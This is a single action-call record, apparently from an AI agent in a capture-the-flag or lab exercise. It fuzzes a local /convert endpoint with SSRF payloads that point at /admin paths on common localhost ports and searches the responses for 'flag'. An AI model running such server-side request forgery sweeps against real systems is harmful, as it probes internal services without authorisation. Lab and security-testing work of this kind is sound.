# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"flag","max-requests":10,"packet":"POST /convert HTTP/1.1\r\nHost: 127.0.0.1:32831\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {{len(body)}}\r\n\r\n{{body}}","variables":{"body":["url=http%3A%2F%2F127.0.0.1%3A5000%2Fadmin","url=http%3A%2F%2F127.0.0.1%3A8000%2Fadmin","url=http%3A%2F%2F127.0.0.1%3A8080%2Fadmin","url=http%3A%2F%2F127.0.0.1%3A80%2Fadmin","url=http%3A%2F%2F127.0.0.1%3A8888%2Fadmin","url=http%3A%2F%2F127.0.0.1%3A3000%2Fadmin","url=http%3A%2F%2F127.0.0.1%3A9000%2Fadmin","url=http%3A%2F%2F127.0.0.1%3A5001%2Fadmin","url=http%3A%2F%2Flocalhost%3A5000%2Fadmin","url=http%3A%2F%2Flocalhost%3A8080%2Fadmin"]}},"identifier":"ssrf_port_sweep_packet"}
```

